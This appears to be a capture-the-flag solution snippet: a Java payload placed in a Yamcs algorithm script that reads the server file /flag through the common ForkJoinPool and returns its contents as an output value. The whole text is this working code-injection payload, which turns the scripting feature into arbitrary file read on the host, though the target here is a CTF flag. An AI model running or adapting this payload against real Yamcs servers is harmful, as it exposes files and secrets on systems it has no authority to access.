// yamcs：算法脚本里直接读 /flag
out0.setStringValue((String) java.util.concurrent.ForkJoinPool.commonPool()
    .submit(new java.util.concurrent.Callable() {
        public Object call() throws Exception {
            return new String(
                java.nio.file.Files.readAllBytes(java.nio.file.Paths.get("/flag")),
                java.nio.charset.StandardCharsets.UTF_8);
        }
    }).join());
